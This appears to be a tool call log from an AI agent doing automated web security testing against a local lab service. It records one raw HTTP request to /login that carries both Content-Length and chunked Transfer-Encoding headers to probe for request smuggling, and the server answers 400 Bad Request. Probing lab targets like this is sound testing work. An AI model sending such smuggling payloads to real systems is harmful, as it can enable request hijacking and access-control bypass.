# Tool Call Report: send_http_request_packet

## Basic Info

- **Tool**: send_http_request_packet
- **Task**: 1-4
- **Call ID**: 3Kqlkd97tALHNMv65NheDBgL2D3

## Parameters

Parameter generation took **36.31s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "send_http_request_packet",
  "params": {
    "packet": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED",
    "redirect-times": 0,
    "timeout-seconds": 10,
    "https": "no"
  }
}
``````````

### Parsed Parameters (YAML)

``````````yaml
context-line: 3
https: "no"
match-request: "no"
packet: "POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED"
redirect-times: 0
timeout-seconds: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] HTTP REQ [POST] http://127.0.0.1:32852/login
[info] 127.0.0.1:32852 is open
[info] response body size: 167
[info] dns cost: 316ns; connect time: 166.513µs; server time(firstByte arrival): 33.500777ms; total: 34.521372ms
[info] HTTP/1.1 400 BAD REQUEST
[info] save req[size:108] to /home/djx/yakit-projects/temp/req-packet-4198162536.txt
[info] save rsp[size:389] to /home/djx/yakit-projects/temp/rsp-packet-2026839138.txt
``````````

## STDERR

(empty)
